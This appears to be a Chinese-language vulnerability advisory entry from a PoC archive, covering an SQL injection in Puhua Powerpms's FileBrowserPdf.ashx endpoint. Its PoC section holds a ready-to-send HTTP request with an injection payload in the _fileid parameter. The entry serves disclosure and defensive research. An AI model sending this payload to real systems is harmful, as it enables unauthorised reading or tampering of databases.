---
title: 普华 Powerpms /PowerPlat/Control/FileBrowserPdf.ashx SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入,HW-2025,AI
vendor: ''
product: 普华Powerpms
published: '2025-07-24'
poc: Public
language: http
source: https://gobysec.net/updates#PuHua
biupoc_url: https://poc.biu.life/ti/TmEaG2S8b4UMIEIts7I8ltQJ5aByXnYjDVqQ3aQM8fVU7BgCiv9JP_Bjk3xgAAvRhdW0hdoD9Q4Pgrfor05TAmnR1VkFnEsqFOnS-L-83_yo2UwNefPwt82C6tY
references:
- https://mrxn.net/jswz/powerpms-Control-FileBrowserPdf-sqli-2.html
- https://nosec.org/m/share/5904.html
- https://ddpoc.com/DVB-2025-9720.html
- https://mrxn.net/tag/SQL%E6%B3%A8%E5%85%A5/page/9
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://mrxn.net/jswz/page/16
---

# 普华 Powerpms /PowerPlat/Control/FileBrowserPdf.ashx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TmEaG2S8b4UMIEIts7I8ltQJ5aByXnYjDVqQ3aQM8fVU7BgCiv9JP_Bjk3xgAAvRhdW0hdoD9Q4Pgrfor05TAmnR1VkFnEsqFOnS-L-83_yo2UwNefPwt82C6tY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入,HW-2025,AI
- **影响产品**：普华Powerpms
- **收录日期**：2025-07-24
- **PoC 状态**：Public

## 描述

普华 Powerpms 是一款企业管理系统，提供多种功能模块以支持企业的日常运营。该漏洞存在于 /PowerPlat/Control/FileBrowserPdf.ashx 接口中，攻击者可通过构造恶意 SQL 查询利用此漏洞，可能导致数据库中的敏感信息泄露、篡改甚至删除，严重威胁系统的安全性。

## PoC

```http
POST /PowerPlat/Control/FileBrowserPdf.ashx HTTP/1.1
Host: 

_fileid=1'and 1<@@VERSION--
```

独立文件：[`pocs/2025/2025_普华-powerpms-powerplat-control-filebrowserpdf-ashx-sql-注入漏洞.http`](../../pocs/2025/2025_普华-powerpms-powerplat-control-filebrowserpdf-ashx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#PuHua
- https://mrxn.net/jswz/powerpms-Control-FileBrowserPdf-sqli-2.html
- https://nosec.org/m/share/5904.html
- https://ddpoc.com/DVB-2025-9720.html
- https://mrxn.net/tag/SQL%E6%B3%A8%E5%85%A5/page/9
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://mrxn.net/jswz/page/16
